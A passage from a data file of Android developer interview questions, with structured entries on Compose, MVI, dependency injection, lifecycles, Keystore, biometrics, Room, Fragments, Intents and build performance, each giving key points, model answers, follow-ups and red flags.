- **Jetpack UDF**: a state holder exposes one immutable UI-state stream (StateFlow) and receives events as plain function calls
- **MVI (Model-View-Intent)**: the strict form of UDF — a single immutable State object per screen, every user action modeled as an Intent, run through a pure reducer (current state + intent → new state)
- **Compose state hoisting**: same UDF idea at composable scale — state down as parameters, events up as lambdas
- **Payoff**: every visual change traces to an event and a state transition — testable without a device, replayable, debuggable with state logs
- **Cost**: one mega state object churns recomposition when unrelated fields change — slice the state or split snapshot state objects per region`,
    answer: `- If you can't trace a pixel back to one event and one state transition, the flow isn't unidirectional
- Apply the same rule at every scale: screen state holder, then hoisted composables
- Reach for strict MVI when you need that guarantee enforced by types, not by convention`,
    followUp: `**Follow-up:** What's a "reducer" in MVI?
> A pure function: \`(currentState, intent) → newState\`. No side effects.

**Follow-up:** What is a Side Effect in MVI and how do you handle it?
> One-shot events that shouldn't be replayed (navigation, snackbar). Use a separate \`SharedFlow<Effect>\` alongside the \`StateFlow<State>\`.

**Follow-up:** How does MVI implement unidirectional data flow strictly, and what breaks if a ViewModel exposes mutable state?`,
    redFlags: `- Two-way binds a text field to ViewModel state and the value ping-pongs (a UDF loop)
- Puts side effects (navigation) in the State object
- Mutates state directly instead of emitting new state
- Confuses Intent (user action) with Android's \`android.content.Intent\``,
  },
  {
    id: 'tech-47',
    type: 'technical',
    num: 47,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'How do you test Compose UI?',
    tags: [ 'testing', 'compose', 'ui', 'composetestrule' ],
    related: [ 'tech-23', 'tech-24' ],
    keyPoints: `- **Rules**: \`createComposeRule()\` hosts content with no Activity of yours; \`createAndroidComposeRule<MainActivity>()\` when you need the real Activity, its resources or Hilt. Tests run as instrumented tests, or on the JVM under Robolectric
- **Finders work on the semantics tree**: \`onNodeWithText\`, \`onNodeWithContentDescription\`, \`onNodeWithTag\` (\`Modifier.testTag\`), \`onAllNodes(hasText("x") and hasClickAction())\`; merged semantics hide children unless you pass \`useUnmergedTree = true\`
- **Actions / assertions**: \`performClick\`, \`performTextInput\`, \`performScrollToIndex\`, \`performTouchInput { swipeUp() }\`; \`assertIsDisplayed\`, \`assertTextEquals\`, \`assertIsEnabled\`, \`assertCountEquals\`
- **Synchronisation**: the rule waits for recomposition and running animations to idle; set \`mainClock.autoAdvance = false\` and \`advanceTimeBy\` to step animations; \`waitUntil { }\` / \`waitUntilExactlyOneExists(...)\` for async data; register an \`IdlingResource\` for work Compose can't see
- **Debugging**: \`onRoot().printToLog("TAG")\` prints the semantics tree — the fastest way to see why a finder fails
- **What to test where**: stateless composables by passing state and lambdas; full screens with a fake repository swapped in through DI (tech-211); semantics-based finders double as accessibility checks
- **Visual regressions**: screenshot tests — Paparazzi (layoutlib), Roborazzi (Robolectric) or Compose Preview Screenshot Testing; keep business logic in JVM tests

\`\`\`kotlin
@get:Rule val rule = createComposeRule()
@Test fun showsErrorAndRetries() {
    var retried = false
    rule.setContent { ErrorState(message = "Offline", onRetry = { retried = true }) }
    rule.onNodeWithText("Offline").assertIsDisplayed()
    rule.onNodeWithText("Retry").performClick()
    assertTrue(retried)
}
\`\`\``,
    answer: `- \`createComposeRule()\` (or \`createAndroidComposeRule<A>()\`) hosts content; find nodes through semantics, act with \`performClick\`, assert with \`assertIsDisplayed\`
- The rule syncs with recomposition and animations; control time with \`mainClock\`, wait for async data with \`waitUntil\`
- Test stateless composables directly, screens with DI fakes, and visuals with screenshot tests (Paparazzi/Roborazzi)`,
    followUp: `**Follow-up:** How do you wait for async operations in Compose tests?
> \`rule.mainClock.advanceTimeBy(ms)\` to advance the clock manually, or \`rule.waitUntil { condition }\` to poll.

**Asked as: How do you test Compose UI? What is the \`ComposeTestRule\`?**`,
    redFlags: `- Has only ever tested ViewModels
- No UI testing experience at all`,
  },
  {
    id: 'tech-51',
    type: 'technical',
    num: 51,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'Why is a service locator (Koin-style get()) riskier than constructor injection?',
    tags: [ 'di', 'service-locator', 'koin', 'hilt' ],
    related: [ 'tech-25', 'tech-26', 'tech-27', 'tech-65' ],
    keyPoints: `- A service locator resolves dependencies at the call site (get<T>()), so the dependency graph is invisible in signatures
- Constructor injection makes every requirement explicit — with Hilt/Dagger a missing binding is a compile error, not a runtime surprise
- The classic failure mode: get<T>() throws only when the code first runs, so untested paths ship crashes
- Hidden dependencies break refactor safety: rename or remove a class and nothing points at the broken get() call sites
- Testing follows from the same property: constructor parameters take fakes directly, while get() demands a booted Koin graph or module overrides per test
- Scoping is runtime bookkeeping (close the scope yourself or leak) versus Hilt tying lifetimes to Android components via annotations
- The honest tradeoff: service locators buy simplicity and runtime flexibility (plugin/module boundaries, small prototypes); the price is late failure detection — not a verdict against Koin itself`,
    answer: `- \`get<T>()\` resolves at the call site, so a signature hides what a class actually needs
- Failure waits until first execution: an untested path ships a crash, where Dagger/Hilt fail the build
- Hidden deps also break refactors (nothing flags stale \`get()\` sites) and leak scopes you must close`,
    followUp: `**Follow-up:** What does "compile-time safety" mean for DI?
> Hilt generates code at build time — missing bindings are compile errors, not runtime crashes. Koin only fails when the dependency is first requested.`,
    redFlags: `- Thinks Koin and Hilt are equivalent in safety`,
  },
  {
    id: 'tech-53',
    type: 'technical',
    num: 53,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'What does "lifecycle-aware" mean, and how do you scope work to a lifecycle correctly?',
    tags: [ 'lifecycle', 'coroutines', 'flow' ],
    related: [ 'tech-6', 'tech-13', 'tech-138', 'tech-89' ],
    keyPoints: `- Lifecycle-aware components observe Lifecycle events and do work only while the owner is at least STARTED
- The classic bug: lifecycleScope.launch { flow.collect() } keeps collecting while backgrounded — gate with repeatOnLifecycle(STARTED) so collection pauses off-screen
- repeatOnLifecycle launches its block on every STARTED and cancels it at STOP; the deprecated launchWhenStarted only pauses dispatch at STOP — the coroutine stays alive, so the upstream producer (a location callback, a network-backed flow) keeps running and buffering while the screen is invisible
- ProcessLifecycleOwner gives app-level foreground/background observation (sessions, timeouts) instead of per-screen wiring
- The Compose equivalents: DisposableEffect ties resource cleanup to composition, and collectAsStateWithLifecycle handles STARTED-aware collection
- The leak pattern to name: an observer registered on a longer-lived lifecycle that captures the Activity — remove the observer in onDestroy or scope it to the right owner`,
    answer: `- Collect UI flows only inside \`repeatOnLifecycle(STARTED)\` (or \`collectAsStateWithLifecycle\` in Compose)
- Let the lifecycle, not manual flags, decide when work starts and stops
- Treat \`launchWhenX\` as legacy (deprecated) — never use it for streams`,
    followUp: `**Follow-up:** Why is launchWhenStarted deprecated in favour of repeatOnLifecycle?
> launchWhenStarted suspends the coroutine at STOP instead of cancelling it, so a \`collect\` keeps its upstream subscription alive in the background — producers keep working and memory is held for an invisible screen. repeatOnLifecycle cancels the block at STOP and starts it again at the next START, so collection genuinely stops and restarts.`,
    redFlags: `- Collects Flows in lifecycleScope.launch with no STARTED gating
- Registers LifecycleEventObservers but never removes them`,
  },
  {
    id: 'tech-54',
    type: 'technical',
    num: 54,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'What causes dropped frames in the rendering pipeline?',
    tags: [ 'performance', 'rendering', 'advanced', 'profiling', 'pipeline' ],
    related: [ 'tech-34', 'tech-35', 'tech-8' ],
    keyPoints: `- Pipeline stages: Input → Animation → Measure → Layout → Draw → GPU (RenderThread) → Display
- Dropped frames occur when any stage takes >16ms (60fps budget)
- Common causes by stage: main thread IO (Input), expensive \`onDraw\` (Draw), deep view hierarchy (Measure/Layout), texture uploads (GPU)
- Tools: Systrace/Perfetto reveals which stage is the bottleneck`,
    answer: `- A frame is a relay: the budget is shared by every stage, so find the stage that overran before optimizing
- Main-thread stages (input, measure/layout, draw recording) and GPU-side stages need different fixes
- Diagnose from a trace, not intuition — the slow stage is usually not the one you suspected`,
    followUp: `**Follow-up:** What is the RenderThread and why was it introduced?
> RenderThread offloads GPU work from the main thread. Introduced in Android 5.0 so animations can continue even when the main thread is briefly busy.`,
    redFlags: `- Blames every dropped frame on "too much work" without saying which stage — main thread or RenderThread/GPU — blew the budget
- Assumes the budget is always 16ms — on a 90Hz or 120Hz display it is ~11ms or ~8ms`,
  },
  {
    id: 'tech-58',
    type: 'technical',
    num: 58,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'How do you implement biometric authentication on Android?',
    tags: [ 'security', 'biometric', 'android-components', 'palo-alto', 'encryption', 'keystore' ],
    related: [ 'tech-37', 'tech-164', 'tech-9' ],
    keyPoints: `- Use \`BiometricPrompt\` (AndroidX) — unified API for fingerprint, face, iris
- \`BiometricManager.canAuthenticate(authenticators)\` — check device capability before showing prompt
- Callback: \`onAuthenticationSucceeded\`, \`onAuthenticationError\`, \`onAuthenticationFailed\`
- Crypto layer: authenticate with a \`CryptoObject\` wrapping a \`Cipher\` backed by a key in Android Keystore — ensures biometric gate is cryptographically enforced`,
    answer: `- Always gate something real: unlock a Keystore key via \`CryptoObject\`, otherwise the prompt is cosmetic
- Check capability up front and offer a device-credential fallback instead of dead-ending the user
- Use \`BiometricPrompt\` only; never talk to fingerprint hardware directly`,
    followUp: `**Follow-up:** What's the difference between \`BIOMETRIC_STRONG\` and \`BIOMETRIC_WEAK\`?
> Strong: Class 3 biometric, usable with \`CryptoObject\` (cryptographic binding). Weak: Class 2, lower security, cannot bind to a crypto key.`,
    redFlags: `- Uses deprecated \`FingerprintManager\` directly
- Shows biometric prompt but doesn't cryptographically enforce it (gate can be bypassed)`,
  },
  {
    id: 'tech-59',
    type: 'technical',
    num: 59,
    difficulty: 'E',
    star: false,
    section: 'Android Core',
    title: 'When would you use a ContentProvider?',
    tags: [ 'android-components', 'storage', 'security' ],
    related: [ 'tech-19', 'tech-37' ],
    keyPoints: `- \`ContentProvider\` exposes structured data to other apps via a content URI (\`content://authority/table\`)
- Used for: sharing data across apps (Contacts, MediaStore), \`FileProvider\` for sharing files securely via Intent
- Query interface mirrors SQLite: \`query()\`, \`insert()\`, \`update()\`, \`delete()\``,
    answer: `- Reach for a \`ContentProvider\` only when another app (or the system) must read your data
- For sharing a file, use \`FileProvider\` with temporary URI grants — never a raw path
- Inside your own app, go straight to Room/DAOs`,
    followUp: `**Follow-up:** When must you use \`FileProvider\` instead of direct file path?
> Android 7.0+ blocks \`file://\` URIs in Intents. \`FileProvider\` wraps the path as a \`content://\` URI with temporary permission.

**Follow-up:** Do you need a ContentProvider to access your own app's Room database?
> No — ContentProvider is for cross-app sharing. Internal data access goes directly through the DAO.`,
    redFlags: `- Creates a ContentProvider for internal app data
- Exports a provider (\`android:exported="true"\`) without read/write permissions`,
  },
  {
    id: 'tech-60',
    type: 'technical',
    num: 60,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'How do you speed up Android Gradle builds?',
    tags: [ 'build', 'gradle', 'performance', 'tooling' ],
    related: [ 'sd-23', 'tech-111', 'tech-93' ],
    keyPoints: `- Enable configuration cache (\`org.gradle.configuration-cache=true\`) — skips Gradle configuration phase on repeat builds
- Enable build cache (\`org.gradle.caching=true\`) — reuses task outputs across builds and CI
- Modularize — feature modules compile independently; only changed modules recompile
- Use \`kotlin.incremental=true\` and \`kapt.incremental.apt=true\`
- Replace \`kapt\` with \`ksp\` (Kotlin Symbol Processing) — significantly faster annotation processing
- R8/ProGuard only in release builds (not debug)`,
    answer: `- Profile first with a build scan; optimize the phase that actually dominates
- Turn on the free wins (build and configuration cache, KSP over kapt) before restructuring anything
- Then invest in module structure so a typical change recompiles as little as possible`,
    followUp: `**Follow-up:** What is the difference between kapt and ksp?
> kapt converts Kotlin to Java stubs then runs Java annotation processors — slow. ksp processes Kotlin directly without stubs — 2–3× faster.`,
    redFlags: `- Upgrades hardware or CI machines before profiling where the build time goes
- Does expensive work (network calls, \`git\` commands) at configuration time in build scripts`,
  },
  {
    id: 'tech-61',
    type: 'technical',
    num: 61,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'Fake vs mock: when do you use each in Android tests?',
    tags: [ 'testing', 'mocking', 'architecture' ],
    related: [ 'tech-23', 'tech-24' ],
    keyPoints: `- Mock: generated object (MockK/Mockito) where you define return values per call. Tight coupling to method calls — fragile if internals change.
- Fake: real but simplified implementation (e.g., \`FakeRepository\` backed by \`HashMap\`). More resilient to refactors, better for integration-style tests.
- Rule: mock infrastructure boundaries (HTTP client, DB). Fake domain abstractions (Repository, Cache).`,
    answer: `- Default to fakes for your own abstractions; they survive refactors
- Mock only at edges you don't own or where the interaction itself is the behaviour
- If a test breaks after a refactor that didn't change behaviour, it was over-mocked`,
    followUp: `**Follow-up:** What is the Arrange-Act-Assert pattern?
> Arrange: set up dependencies and state. Act: invoke the system under test. Assert: verify output/state/interactions.`,
    redFlags: `- Mocks everything including simple data classes
- Writes tests that verify private implementation details via mocks (over-mocking)`,
  },
  {
    id: 'tech-62',
    type: 'technical',
    num: 62,
    difficulty: 'H',
    star: false,
    section: 'Performance & Security',
    title: 'How does the Android Keystore protect keys?',
    tags: [ 'security', 'keystore', 'biometric', 'advanced', 'palo-alto', 'encryption' ],
    related: [ 'tech-37', 'tech-164', 'tech-58' ],
    keyPoints: `- Android Keystore stores cryptographic keys in a secure hardware enclave (TEE or StrongBox) — keys never leave hardware in plaintext
- Generate a key: \`KeyPairGenerator\` or \`KeyGenerator\` with \`KeyStore.getInstance("AndroidKeyStore")\`
- Specify constraints: \`userAuthenticationRequired\`, \`invalidatedByBiometricEnrollment\`, \`keyValidityDuration\`
- Use cases: Keystore master key protecting app-level field encryption, biometric crypto gates, HTTPS client certificates`,
    answer: `- Put key material in the Keystore and keep only ciphertext in app storage
- Add constraints (user auth, biometric-enrollment invalidation, validity window) to match the threat model
- Plan for key loss — design data so a wiped key means re-login, not a crash`,
    followUp: `**Follow-up:** What happens to a Keystore key if the user enrolls a new fingerprint?
> If \`invalidatedByBiometricEnrollment = true\`, the key is permanently deleted — prevents an attacker adding a fingerprint to bypass auth.

**Follow-up:** What guarantees does the Android Keystore provide, and how does it work with hardware-backed keys?`,
    redFlags: `- Stores encrypted keys in SharedPreferences (no hardware protection)
- Assumes Keystore keys survive app uninstall, or migrate to a new device through backup/restore`,
  },
  {
    id: 'tech-63',
    type: 'technical',
    num: 63,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'How do Baseline Profiles speed up startup?',
    tags: [ 'performance', 'startup', 'profiling', 'advanced', 'baseline-profile' ],
    related: [ 'tech-35', 'tech-114', 'tech-111', 'tech-110' ],
    keyPoints: `- Baseline Profiles pre-compile a subset of app bytecode to native (AOT) at install time, reducing JIT compilation during first run
- Result: published measurements land around 20–40% faster startup and less jank on cold start and early interactions (better time-to-interactive) — the effect varies with app size, device tier, and Android version
- Coverage is exact: only the methods listed in the profile are precompiled; any path you did not record still starts interpreted/JIT
- Generation: a \`BaselineProfileRule\` test (in a \`:baselineprofile\` module driven by the Baseline Profile Gradle plugin) runs the startup journey plus critical user journeys on a device or Gradle Managed Device; the plugin writes the rules into \`src/<variant>/generated/baselineProfiles/baseline-prof.txt\`, which you commit
- AGP compiles the rules into the APK/AAB. Play uses them at install time; for sideloaded or non-Play installs the \`androidx.profileinstaller\` library installs the profile so ART can compile it in the background. Works from Android 7 (API 24)
- Libraries (Compose, RecyclerView, Fragment) ship their own profiles that merge into yours — your profile covers your app code
- Verify with Macrobenchmark comparing \`CompilationMode.None()\` vs \`CompilationMode.Partial(BaselineProfileMode.Require)\`, not by feel`,
    answer: `- Treat a Baseline Profile as the default first fix for slow cold start and first-interaction jank
- Profile the journeys users actually hit first — anything you don't record gets no benefit
- Regenerate it whenever those journeys change; a stale profile silently stops paying off`,
    followUp: `**Follow-up:** What is the difference between a Baseline Profile and a Startup Profile?
> Same rule format, different consumer. A Baseline Profile tells ART which methods to AOT-compile at install. A Startup Profile (generated with \`includeInStartupProfile = true\`) is consumed by R8 at build time to lay out DEX files so startup classes sit together in the primary DEX, cutting class-loading and page-fault cost on cold start. Apps typically ship both.

**Follow-up:** How do you measure whether a Baseline Profile can improve startup, and how do you generate one?`,
    redFlags: `- Thinks Baseline Profiles are only for library code
- Expects R8 alone to fix startup — R8 shrinks and optimizes bytecode but does nothing about interpreting/JIT-compiling it on first run`,
  },
  {
    id: 'tech-64',
    type: 'technical',
    num: 64,
    difficulty: 'M',
    star: false,
    section: 'Jetpack',
    title: 'How do you handle different screen sizes and orientations in Compose?',
    tags: [ 'compose', 'ui', 'responsive', 'adaptive' ],
    related: [ 'tech-138', 'tech-34' ],
    keyPoints: `- \`WindowSizeClass\` (Material3) — compact / medium / expanded buckets for width and height
- \`BoxWithConstraints\` for local size-aware layouts
- Adaptive layouts: \`NavigationSuiteScaffold\` auto-switches between bottom nav (compact) and side rail (expanded)
- \`LocalConfiguration.current\` for raw screen info (less preferred)
- Avoid hardcoded dp values for major layout decisions — use \`WindowSizeClass\` instead
- Size classes come from the **window**, not the device: split-screen, freeform windows and foldable postures change them at runtime, so read them reactively (\`currentWindowAdaptiveInfo()\`) and keep state in a ViewModel so a resize doesn't lose it
- Android 16 (targetSdk 36) ignores \`screenOrientation\`, \`resizeableActivity=false\` and aspect-ratio limits on large screens (smallest width ≥ 600dp), so a "portrait-only" app is stretched and rotated anyway — adaptive layout is no longer optional there`,
    answer: `- Branch layout on window size classes, not device type or orientation
- Decide at the top of the screen and pass the decision down; use local constraints only for leaf components
- Test compact, medium and expanded widths as part of the normal workflow`,
    followUp: `**Follow-up:** How do you test layout on different screen sizes without a device?
> Android Studio preview with \`@PreviewScreenSizes\` annotation or Resizable Emulator.`,
    redFlags: `- Hardcodes layout for phone only
- Uses \`Resources.getSystem().displayMetrics\` directly in composables`,
  },
  {
    id: 'tech-65',
    type: 'technical',
    num: 65,
    difficulty: 'H',
    star: false,
    section: 'Engineering',
    title: 'Hilt vs Koin: which do you pick, and why?',
    tags: [ 'di', 'hilt', 'koin', 'architecture' ],
    related: [ 'tech-25', 'tech-26', 'tech-27' ],
    keyPoints: `- The safety difference (build-time graph validation vs failure on first \`get()\`) is covered in tech-51 and tech-168; this is the team/project decision around it
- Hilt: Dagger underneath — steep learning curve, annotation-processing codegen adds build time (KSP is supported, so kapt is no longer required), Android-only
- Koin: plain Kotlin DSL resolved at runtime, fast to learn, no codegen by default, runs on Kotlin Multiplatform; the optional Koin Annotations (KSP) plugin and \`verify()\` tests claw back some compile/CI-time checking
- Hilt integrates with \`@HiltViewModel\`, \`@AndroidEntryPoint\`, Compose navigation, WorkManager — all via Android Jetpack
- Koin integrates with \`viewModel\`, \`get()\`, easy for KMM

**When to pick:**
- Hilt: large team, high correctness bar, full Android project
- Koin: rapid prototyping, KMM shared code, small team with Kotlin familiarity`,
    answer: `- Choose on team and platform, not taste: Android-only and many contributors → Hilt
- Kotlin Multiplatform shared code or a small, fast-moving team → Koin
- Whichever you pick, keep classes on constructor injection so switching later is a wiring change`,
    followUp: `**Follow-up:** What are the tradeoffs of Koin's runtime resolution compared with Hilt's compile-time graph?

**Asked as: Hilt vs Koin — architecture, tradeoffs, when to pick each.**`,
    redFlags: `- Proposes migrating a working codebase from one to the other with no concrete pain point driving it
- Uses Hilt without understanding the Dagger component hierarchy underneath`,
  },
  {
    id: 'tech-67',
    type: 'technical',
    num: 67,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'Walk me through the Fragment lifecycle.',
    tags: [ 'fragments', 'lifecycle' ],
    related: [ 'tech-6', 'tech-53' ],
    keyPoints: `- \`onAttach\` → \`onCreate\` → \`onCreateView\` → \`onViewCreated\` → \`onStart\` → \`onResume\`
- \`onPause\` → \`onStop\` → \`onDestroyView\` → \`onDestroy\` → \`onDetach\`
- \`onCreateView\`: inflate and return the layout — keep it lightweight (no binding to views here)
- \`onViewCreated\`: called immediately after; safe to access views, set up observers, click listeners
- Key: views are destroyed in \`onDestroyView\` but the Fragment instance lives on (backstack). Null ViewBinding reference in \`onDestroyView\` to avoid leaks.`,
    answer: `- Put view wiring in \`onViewCreated\` and view teardown in \`onDestroyView\`
- Remember the fragment outlives its view on the back stack — never hold view references past it
- Observe with \`viewLifecycleOwner\`, not the fragment itself`,
    followUp: `**Follow-up:** What survives a config change in a Fragment?
> A \`ViewModel\` scoped to the Fragment survives. Fragment arguments (\`setArguments\`) survive as they're in the Bundle.

**Follow-up:** What is the difference between onCreateView and onViewCreated?`,
    redFlags: `- Sets up observers or click listeners in \`onCreateView\` instead of \`onViewCreated\`
- Holds a ViewBinding reference past \`onDestroyView\` (memory leak)`,
  },
  {
    id: 'tech-68',
    type: 'technical',
    num: 68,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'How do Fragments communicate with each other and with their host Activity?',
    tags: [ 'fragments', 'architecture', 'viewmodel' ],
    related: [ 'tech-75', 'tech-67' ],
    keyPoints: `- **Shared ViewModel** (recommended): two fragments in the same activity share a ViewModel scoped to the activity — state flows through the VM, no direct references
- **Fragment Result API** (Jetpack): \`setFragmentResult\` / \`setFragmentResultListener\` — decoupled, safe for back-stack scenarios
- **Interface listener** (legacy): Fragment defines a listener interface, Activity implements it, Fragment calls it via \`requireActivity() as MyListener\` — tightly coupled`,
    answer: `- Share state through an activity-scoped ViewModel; send one-off results through the Fragment Result API
- Keep fragments ignorant of each other and of the concrete host Activity
- Treat direct Activity casts and event buses as legacy to migrate away from`,
    followUp: `**Follow-up:** Why is the interface approach considered legacy?
> Fragment holds a direct reference to the Activity, creating tight coupling and making unit tests hard. SharedViewModel and Fragment Result API are fully decoupled.`,
    redFlags: `- Calls \`getActivity().someField\` directly from a Fragment
- Uses global event buses (RxBus, EventBus) — hard to reason about, global state`,
  },
  {
    id: 'tech-69',
    type: 'technical',
    num: 69,
    difficulty: 'E',
    star: true,
    section: 'Android Core',
    title: 'What is the difference between Explicit and Implicit Intents?',
    tags: [ 'intents', 'android-components', 'palo-alto' ],
    related: [ 'tech-70', 'tech-32', 'tech-33' ],
    keyPoints: `- **Explicit Intent**: specifies the exact component class to start — used for in-app navigation (\`Intent(this, DetailActivity::class.java)\`)
- **Implicit Intent**: specifies an action and lets Android find a matching app — used for system actions (\`Intent(Intent.ACTION_VIEW, uri)\`)
- Android resolves implicit intents by matching against all installed apps' \`<intent-filter>\` declarations`,
    answer: `- Explicit names the target class — \`Intent(this, DetailActivity::class.java)\`, in-app
- Implicit names an action/data and Android finds a handler — \`ACTION_VIEW\` style
- Resolution matches against installed apps' \`<intent-filter>\` declarations`,
    followUp: `**Follow-up:** Why prefer explicit intents for in-app navigation?
> Implicit intents rely on string matching — another app could intercept them. Explicit intents are type-safe and predictable.

**Follow-up:** What happens if no app handles an implicit intent?
> \`ActivityNotFoundException\` at runtime. Catch it around \`startActivity\` (or use \`Intent.createChooser\`). The old \`resolveActivity(packageManager) != null\` pre-check is unreliable since Android 11 package visibility: without a matching \`<queries>\` entry in the manifest it returns null even when a handler exists.`,
    redFlags: `- Uses implicit intents for in-app navigation
- Doesn't guard against the no-handler case`,
  },
  {
    id: 'tech-70',
    type: 'technical',
    num: 70,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'How does Android resolve implicit intents?',
    tags: [ 'intents', 'android-components', 'manifest' ],
    related: [ 'tech-69', 'tech-33' ],
    keyPoints: `- \`<intent-filter>\` declared in \`AndroidManifest.xml\` — tells the system "my component handles intents with this action, category, and data"
- Matching rules: action test, category test, data test — all three must pass
- \`CATEGORY_DEFAULT\` must be in the filter for an Activity to receive implicit intents via \`startActivity\`
- If multiple apps match, the system shows a chooser`,
    answer: `- Declare filters as narrowly as you can — every extra action or data pattern is a new entry point into your app
- Remember implicit \`startActivity\` needs \`CATEGORY_DEFAULT\`, the most common reason a filter "doesn't match"
- Prefer explicit intents inside your own app; implicit ones are for cross-app handoff`,
    followUp: `**Follow-up:** What is \`action.MAIN\` + \`category.LAUNCHER\`?
> Marks the entry-point Activity — appears in the device launcher. Every app needs exactly one.`,
    redFlags: `- Uses implicit intents to navigate between screens of their own app
- Declares a broad filter on an exported Activity without validating incoming extras`,
  },
  {
    id: 'tech-71',
    type: 'technical',
    num: 71,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'How do tasks, the back stack and `launchMode` work?',
    tags: [ 'lifecycle', 'activity', 'navigation' ],
    related: [ 'tech-6', 'tech-28', 'tech-29' ],
    keyPoints: `- **Task**: a stack of Activities the user navigates through. Back press pops the stack.
- \`launchMode\` controls instance creation:
  - \`standard\` (default): always creates a new instance
  - \`singleTop\`: reuses the existing instance if it's already on top — calls \`onNewIntent()\`
  - \`singleTask\`: one instance per task — brings to front, clears everything above it, calls \`onNewIntent()\`
  - \`singleInstance\`: one instance in its own dedicated task
  - \`singleInstancePerTask\` (Android 12+): the root of its own task, but several such tasks may exist
- Intent flags override per launch: \`FLAG_ACTIVITY_NEW_TASK\`, \`FLAG_ACTIVITY_CLEAR_TOP\`, \`FLAG_ACTIVITY_SINGLE_TOP\`; \`taskAffinity\` decides which task a new-task activity joins`,
    answer: `- Leave \`standard\` as the default and change \`launchMode\` only for a concrete duplicate-instance problem
- Any non-standard mode means handling \`onNewIntent()\`, or the new data is silently ignored
- In single-activity apps most of this moves into the navigation back stack instead`,
    followUp: `**Follow-up:** When would you use \`singleTop\`?
> Push notifications that open a detail screen — prevents duplicate activities when the user is already on that screen.`,
    redFlags: `- Thinks \`singleTask\` and \`singleInstance\` are the same
- Sets \`singleInstance\` on a normal screen and breaks Back and Recents behaviour`,
  },
  {
    id: 'tech-72',
    type: 'technical',
    num: 72,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'How do Room\'s components and schema migrations work?',
    tags: [ 'storage', 'room', 'data', 'palo-alto', 'migration' ],
    related: [ 'sd-8', 'tech-19', 'sd-18' ],
    keyPoints: `- \`@Entity\`: maps a Kotlin class to a DB table. Fields map to columns; use \`@PrimaryKey\`, \`@ColumnInfo\`, \`@Embedded\`, \`@Relation\`.
- \`@Dao\`: interface with \`@Query\`, \`@Insert\`, \`@Update\`, \`@Delete\` — Room generates the implementation. Can return \`Flow<T>\` for reactive queries.
- \`@Database\`: abstract class extending \`RoomDatabase\`, lists entities and schema version.
- \`@TypeConverter\`: converts non-primitive types Room can't store natively (e.g., \`Date\` ↔ \`Long\`)
- Migrations: \`addMigrations(Migration(1, 2) { db -> db.execSQL("ALTER TABLE ...") })\`. \`fallbackToDestructiveMigration()\` only in dev.`,
    answer: `- Keep DAOs pure data access — queries in, \`Flow\`/\`suspend\` out, no networking or business rules
- Treat every schema version bump as a release item: migration plus test, never a destructive fallback in production
- Add a \`@TypeConverter\` only for simple value types; model real relationships with tables`,
    followUp: `**Follow-up:** What happens if you bump the DB version without providing a migration?
> Room throws \`IllegalStateException\` at runtime — you must provide a migration or use \`fallbackToDestructiveMigration()\` (wipes all data).

**Follow-up:** What are the key rules to handle a schema change safely with a Room migration?`,
    redFlags: `- Makes network calls inside a DAO
- Uses \`fallbackToDestructiveMigration()\` in production
- Serializes whole object graphs into a JSON column through a TypeConverter instead of modelling tables`,
  },
  {
    id: 'tech-73',
    type: 'technical',
    num: 73,
    difficulty: 'E',
    star: true,
    section: 'Android Core',
    title: 'How does ViewBinding compare to `findViewById` and DataBinding?',
    tags: [ 'ui', 'viewbinding', 'fragments' ],
    related: [ 'tech-67', 'tech-8' ],
    keyPoints: `- **ViewBinding**: generates a binding class per XML layout at compile time — type-safe, null-safe view access. Enable with \`buildFeatures { viewBinding = true }\`.
- **\`findViewById\`**: no type safety, returns nullable, verbose, prone to \`ClassCastException\`.
- **DataBinding**: superset of ViewBinding — supports two-way binding expressions in XML and \`@BindingAdapter\`. More powerful but more complex.

\`\`\`kotlin
// Fragment pattern — null in onDestroyView to prevent leaks
private var _binding: FragmentHomeBinding? = null
private val binding get() = _binding!!
override fun onCreateView(i, c, s) = FragmentHomeBinding.inflate(i, c, false).also { _binding = it }.root
override fun onDestroyView() { super.onDestroyView(); _binding = null }
\`\`\``,
    answer: `- Use ViewBinding for every View-based screen; there is no reason for new \`findViewById\`
- Pick DataBinding only if you truly want expressions in XML — most teams don't
- In Fragments, scope the binding to the view lifecycle`,
    followUp: `**Follow-up:** How do you reuse an existing ViewBinding layout inside a Compose screen?
> Use the \`AndroidViewBinding(MyLayoutBinding::inflate) { ... }\` composable from \`androidx.compose.ui:ui-viewbinding\` — it inflates the layout once and hands you the binding in the update block, a common bridge during XML → Compose migration.`,
    redFlags: `- Still using \`findViewById\` in new code
- Doesn't null the binding in \`onDestroyView\``,
  },
  {
    id: 'tech-74',
    type: 'technical',
    num: 74,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'What is the Repository pattern for?',
    tags: [ 'architecture', 'repository', 'mvvm', 'clean-architecture' ],
    related: [ 'tech-75', 'tech-45', 'sd-18' ],
    keyPoints: `- Repository abstracts all data access behind a single API — ViewModel doesn't know whether data comes from network, cache, or DB
- Responsibilities: coordinate multiple sources (Retrofit + Room), enforce caching strategy, expose clean \`Flow<T>\` or suspend functions
`,
    answer: `- Put the "where does this data come from" decision in exactly one class per data type
- Expose domain types and \`Flow\`/\`suspend\` APIs — nothing Retrofit- or Room-shaped leaks upward
- If a ViewModel can tell whether data came from cache, the abstraction has failed`,
    followUp: `**Follow-up:** Network and Room both have the data — which one does the UI read?
> Room only. The network response is written into the DB and the UI observes the DAO \`Flow\` through the repository, so there is a single source of truth and online/offline states can't diverge. Offline-first sync and conflict handling build on this (sd-18).

**Asked as: What is the Repository Pattern? Why does it sit between ViewModel and data sources?**`,
    redFlags: `- ViewModel calls Retrofit or Room directly
- Repository mixes network, DB, and UI logic in one class`,
  },
  {
    id: 'tech-75',
    type: 'technical',
    num: 75,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'MVC vs MVP vs MVVM: what are the differences?',
